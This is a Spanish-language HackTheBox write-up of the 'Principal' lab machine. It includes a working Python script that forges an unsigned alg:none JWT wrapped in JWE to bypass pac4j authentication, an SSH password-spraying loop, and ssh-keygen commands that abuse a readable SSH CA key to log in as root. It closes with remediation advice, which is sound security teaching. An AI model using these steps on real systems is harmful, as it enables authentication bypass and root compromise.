# HTB — Principal | Write-Up

| Campo | Detalle |
|-------|---------|
| **OS** | Linux (Ubuntu 24.04) |
| **Dificultad** | Medium |
| **IP** | 10.129.244.220 |
| **Vector principal** | JWT `alg:none` bypass en JWE anidado |
| **Técnicas** | OSINT de JS, JWT/JWE forgery, SSH Certificate Authority abuse |

---

## Técnicas y conceptos aprendidos

Antes de comenzar, un resumen de lo que esta máquina enseña:

| Técnica | Descripción |
|---------|-------------|
| **JavaScript source analysis** | Extraer endpoints, lógica de auth y esquema de tokens del JS del frontend |
| **JWKS enumeration** | Obtener la clave pública RSA del servidor desde `/api/auth/jwks` |
| **JWE (JSON Web Encryption)** | Entender la diferencia entre cifrado (JWE) y firma (JWS) en tokens JWT |
| **JWT `alg:none` attack** | Crear tokens sin firma cuando el servidor no valida el algoritmo del inner JWT |
| **JWE nested token forgery** | Cifrar un JWT malicioso con la clave pública del servidor para bypassear autenticación |
| **Credential exposure via API** | Contraseñas expuestas en endpoints API autenticados |
| **SSH Certificate Authority** | Entender cómo funciona un SSH CA: firmar certificados para autenticarse como cualquier usuario |
| **Linux group enumeration** | Identificar accesos privilegiados a través de membresía en grupos no estándar |
| **SSH cert-based privilege escalation** | Usar una CA key robada para firmar un certificado y autenticarse como root |

---

## Fase 1 — Reconocimiento

### 1.1 Escaneo de puertos

```bash
nmap -sC -sV -oN scan_principal.txt 10.129.244.220
```

**Resultados:**

| Puerto | Estado | Servicio | Versión |
|--------|--------|----------|---------|
| 22/tcp | open | SSH | OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 |
| 8080/tcp | open | HTTP | Jetty (Java) |

**Hallazgo clave en el header HTTP:**
```
X-Powered-By: pac4j-jwt/6.0.3
```

> Esto revela el framework de autenticación y su versión exacta — información muy valiosa para buscar vulnerabilidades específicas.

---

## Fase 2 — Enumeración Web

### 2.1 Inspección del frontend

`http://10.129.244.220:8080` redirige a `/login`. El HTML incluye:

```html
<script src="/static/js/app.js"></script>
```

### 2.2 Análisis de `/static/js/app.js`

> **Técnica:** Los archivos JavaScript del frontend suelen revelar la arquitectura interna de la aplicación — endpoints, roles, lógica de autenticación y a veces credenciales.

El archivo expone toda la arquitectura:

```javascript
/**
 * Token handling:
 * - Tokens son JWE cifrados con RSA-OAEP-256 + A128GCM
 * - Inner JWT firmado con RS256
 * - JWKS en /api/auth/jwks provee la public key de cifrado
 * - Claims: sub, role, iss, iat, exp
 */

const JWKS_ENDPOINT      = '/api/auth/jwks';   // clave pública RSA
const AUTH_ENDPOINT      = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT     = '/api/users';
const SETTINGS_ENDPOINT  = '/api/settings';

const ROLES = {
    ADMIN:   'ROLE_ADMIN',
    MANAGER: 'ROLE_MANAGER',
    USER:    'ROLE_USER'
};
```

Sabemos que los tokens son **JWE anidados**: un JWS (JWT firmado con RS256) cifrado dentro de un JWE (RSA-OAEP-256 + A128GCM).

### 2.3 Enumeración de JWKS

```bash
curl http://10.129.244.220:8080/api/auth/jwks
```

```json
{
  "keys": [{
    "kty": "RSA",
    "e": "AQAB",
    "kid": "enc-key-1",
    "n": "lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX..."
  }]
}
```

> **Concepto — JWKS:** JSON Web Key Set. Es un endpoint estándar que expone las claves públicas del servidor. En este caso, es la clave de *cifrado* RSA (para JWE), no la de firma.

---

## Fase 3 — Explotación Web

### 3.1 Comprensión de la estructura del token

El flujo de autenticación normal sería:

```
Login → Servidor crea: JWE { JWS(RS256, claims) }
                              └─ firmado con clave privada RS256
        └─ cifrado con clave privada RSA del servidor
```

El cliente recibe el JWE opaco. Para verificarlo, el servidor:
1. **Descifra** el JWE con su clave privada RSA
2. **Verifica la firma** del inner JWT con su clave pública RS256

### 3.2 Vulnerabilidad — JWT `alg:none` en JWE anidado

> **Técnica — JWT `alg:none` attack:** El RFC 7519 define `"alg": "none"` como un JWT no firmado. Si el servidor no valida el algoritmo del inner JWT, acepta tokens sin firma, permitiendo falsificar cualquier identidad.

La vulnerabilidad en `pac4j-jwt 6.0.3`: el servidor valida correctamente el cifrado JWE, pero **no exige firma en el inner JWT**.

Flujo atacante:
```
Atacante crea: JWE { JWT(alg:none, role:ROLE_ADMIN) }
                     └─ sin firma
               └─ cifrado con la PUBLIC KEY del servidor (obtenida de /api/auth/jwks)

Servidor:
  1. Descifra JWE ✓ (la clave pública es de acceso público)
  2. Lee inner JWT con alg:none
  3. NO verifica firma ← vulnerabilidad
  4. Acepta claims → autenticado como ROLE_ADMIN ✓
```

### 3.3 Script de explotación

```python
from jwcrypto import jwt as jwcrypto_jwt, jwk
import json, time, urllib.request, base64

def b64url_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

# 1. Obtener clave pública RSA del servidor
resp = urllib.request.urlopen('http://10.129.244.220:8080/api/auth/jwks')
server_pub_key = jwk.JWK(**json.loads(resp.read())['keys'][0])

# 2. Crear inner JWT sin firma (alg:none)
now = int(time.time())
header  = {"alg": "none"}
payload = {
    "sub": "admin",
    "role": "ROLE_ADMIN",
    "iss": "principal-platform",
    "iat": now,
    "exp": now + 3600
}
# Formato: base64(header).base64(payload).  <- firma vacía
inner_jwt = (
    f"{b64url_encode(json.dumps(header))}"
    f".{b64url_encode(json.dumps(payload))}."
)

# 3. Cifrar el inner JWT en un JWE usando la clave pública del servidor
jwe_token = jwcrypto_jwt.JWT(
    header={"alg": "RSA-OAEP-256", "enc": "A128GCM", "kid": "enc-key-1"},
    claims=inner_jwt
)
jwe_token.make_encrypted_token(server_pub_key)
print(jwe_token.serialize())
```

### 3.4 Extracción de datos con el token forjado

```bash
TOKEN=$(python3 forge_token.py)

# Listar usuarios
curl -s -H "Authorization: Bearer $TOKEN" \
  http://10.129.244.220:8080/api/users | python3 -m json.tool

# Obtener configuración del sistema
curl -s -H "Authorization: Bearer $TOKEN" \
  http://10.129.244.220:8080/api/settings | python3 -m json.tool
```

**Usuarios encontrados en `/api/users`:**

| Username | Rol | Nota |
|----------|-----|------|
| admin | ROLE_ADMIN | Sarah Chen — IT Security |
| **svc-deploy** | **deployer** | **Service account for automated deployments via SSH certificate auth** |
| jthompson | ROLE_USER | Backend team lead |
| amorales | ROLE_USER | Frontend developer |
| bwright | ROLE_MANAGER | Operations manager |
| kkumar | ROLE_ADMIN | Security analyst (inactive) |
| mwilson | ROLE_USER | QA engineer |
| lzhang | ROLE_MANAGER | Engineering director |

**Credencial en texto plano en `/api/settings`:**

```json
{
  "security": {
    "encryptionKey": "D3pl0y_$$H_Now42!"
  },
  "infrastructure": {
    "sshCertAuth": "enabled",
    "sshCaPath": "/opt/principal/ssh/"
  }
}
```

> **Hallazgo:** Contraseña hardcodeada en un endpoint de configuración. Aunque el endpoint requiere autenticación, una vez bypasseada queda expuesta.

---

## Fase 4 — Acceso Inicial (Foothold)

### 4.1 Validación de credenciales vía SSH

Con la contraseña `D3pl0y_$$H_Now42!` probamos todos los usuarios conocidos:

```bash
# Método: SSH_ASKPASS para autenticación no interactiva en scripts
cat > /tmp/askpass.sh << 'EOF'
#!/bin/bash
echo 'D3pl0y_$$H_Now42!'
EOF
chmod +x /tmp/askpass.sh

for user in admin svc-deploy jthompson amorales bwright kkumar mwilson lzhang; do
  result=$(SSH_ASKPASS=/tmp/askpass.sh DISPLAY=:0 setsid ssh \
    -o StrictHostKeyChecking=no \
    -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no \
    $user@10.129.244.220 'whoami' 2>&1)
  echo "$user: $result"
done
```

**Resultado:** Solo `svc-deploy` autentica exitosamente.

```bash
ssh svc-deploy@10.129.244.220
# Password: D3pl0y_$$H_Now42!
```

### 4.2 User flag

```bash
cat ~/user.txt
# 287b2e7123155fb5a81f60e58726f7a1
```

---

## Fase 5 — Enumeración Post-Explotación

### 5.1 Contexto del usuario

```bash
id
# uid=1001(svc-deploy) gid=1002(svc-deploy) groups=1002(svc-deploy),1001(deployers)
```

> **Técnica — Enumeración de grupos:** El grupo `deployers` no es estándar. Siempre investigar grupos personalizados, ya que suelen otorgar acceso a recursos sensibles del sistema.

### 5.2 Recursos accesibles por el grupo `deployers`

```bash
find / -group deployers -readable 2>/dev/null
```

```
/etc/ssh/sshd_config.d/60-principal.conf
/opt/principal/ssh/
/opt/principal/ssh/README.txt
/opt/principal/ssh/ca            <-- Clave PRIVADA del SSH CA
```

### 5.3 Configuración SSH personalizada

```bash
cat /etc/ssh/sshd_config.d/60-principal.conf
```

```
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```

> **Concepto — `TrustedUserCAKeys`:** Esta directiva le indica a sshd que confíe en cualquier certificado SSH firmado por la CA cuya clave pública aparece en ese archivo. Quien tenga la **clave privada** del CA puede emitir certificados para cualquier usuario del sistema.

### 5.4 Clave privada del CA expuesta

```bash
cat /opt/principal/ssh/ca
# -----BEGIN OPENSSH PRIVATE KEY-----
# b3BlbnNzaC1rZXktdjEAAAA...
# -----END OPENSSH PRIVATE KEY-----
```

La clave privada del SSH CA es **legible por cualquier miembro del grupo `deployers`** — error de permisos crítico.

---

## Fase 6 — Escalada de Privilegios (root)

### 6.1 Concepto — SSH Certificate Authority

> **Técnica — SSH CA abuse:** Un SSH CA es un par de claves RSA/ECDSA usado para *firmar* claves públicas de usuarios. El sshd, configurado con `TrustedUserCAKeys`, autenticará a cualquier usuario cuya clave pública esté firmada por ese CA, sin necesidad de estar en `authorized_keys`. Controlando la clave privada del CA, podemos emitir certificados para **cualquier usuario**, incluyendo `root`.

### 6.2 Flujo de escalada

```
1. Exfiltrar CA private key (/opt/principal/ssh/ca)
2. Generar nuestro propio keypair RSA temporal
3. Firmar nuestra public key con el CA → certificado válido para "root"
4. Autenticar via SSH usando nuestro keypair + certificado firmado
```

### 6.3 Explotación

```bash
# Paso 1: Guardar la clave privada del CA (exfiltrada de /opt/principal/ssh/ca)
vim /tmp/ca_key   # pegar el contenido
chmod 600 /tmp/ca_key

# Paso 2: Generar keypair temporal
ssh-keygen -t rsa -b 2048 -f /tmp/root_key -N "" -q

# Paso 3: Firmar la clave pública con el CA para el principal "root"
#   -s  : clave privada del CA
#   -I  : identidad del certificado (label)
#   -n  : principals autorizados (usuarios del sistema)
#   -V  : validez del certificado
ssh-keygen -s /tmp/ca_key \
           -I "pwned_cert" \
           -n root \
           -V +1h \
           /tmp/root_key.pub

# Resultado: se crea /tmp/root_key-cert.pub

# Paso 4: Autenticar como root
ssh -o StrictHostKeyChecking=no \
    -i /tmp/root_key \
    -i /tmp/root_key-cert.pub \
    root@10.129.244.220
```

### 6.4 Root flag

```bash
cat /root/root.txt
# f54cd2272dc204ff52b778a41da47b56
```

---

## Cadena de ataque completa

```
[Nmap] Puerto 8080 → Jetty + pac4j-jwt/6.0.3
          │
          ▼
[/static/js/app.js] → endpoints + esquema JWT (JWE anidado)
          │
          ▼
[/api/auth/jwks] → RSA public key (kid: enc-key-1)
          │
          ▼
[JWT Forgery] → JWE{ alg:none JWT con ROLE_ADMIN } cifrado con pub key del servidor
          │
          ▼
[/api/settings] → password: D3pl0y_$$H_Now42!
[/api/users]    → username: svc-deploy
          │
          ▼
[SSH] svc-deploy:D3pl0y_$$H_Now42! → foothold + user.txt
          │
          ▼
[id] → grupo: deployers
[find] → /opt/principal/ssh/ca (CA private key legible)
[sshd_config] → TrustedUserCAKeys habilitado
          │
          ▼
[ssh-keygen -s ca_key -n root] → certificado firmado para root
          │
          ▼
[SSH root] → root.txt ✓
```

---

## Vulnerabilidades identificadas

| # | Vulnerabilidad | CWE | Impacto |
|---|---------------|-----|---------|
| 1 | JWT `alg:none` aceptado en inner JWT de JWE | CWE-347 | Bypass de autenticación completo |
| 2 | Contraseña en texto plano en endpoint API | CWE-312 | Exposición de credenciales |
| 3 | Clave privada SSH CA con permisos de grupo | CWE-732 | Escalada a root |
| 4 | `PermitRootLogin prohibit-password` no protege contra cert auth | CWE-285 | Acceso root sin password |

---

## Remediación

**1. JWT `alg:none` bypass**
```java
// pac4j: configurar lista blanca de algoritmos permitidos
JwtAuthenticator authenticator = new JwtAuthenticator();
authenticator.addSignatureConfiguration(
    new RSASignatureConfiguration(rsaKeyPair)  // solo RS256
);
// Nunca usar: new SignatureConfiguration() sin algoritmo definido
```

**2. Credenciales en API**
- Nunca almacenar ni retornar secrets en respuestas de API.
- Usar variables de entorno o un gestor de secretos (Vault, AWS Secrets Manager).

**3. Permisos del SSH CA**
```bash
# Solo root debe tener acceso a la clave privada
chown root:root /opt/principal/ssh/ca
chmod 600 /opt/principal/ssh/ca
```

**4. Restricción de principals SSH**
```
# /etc/ssh/sshd_config
AuthorizedPrincipalsFile /etc/ssh/auth_principals/%u
# Crear /etc/ssh/auth_principals/root con los principals permitidos
# NO incluir "root" como principal válido para cuentas de servicio
```

---

*Write-up realizado en entorno controlado de HackTheBox. Todos los ataques se ejecutaron contra infraestructura autorizada.*
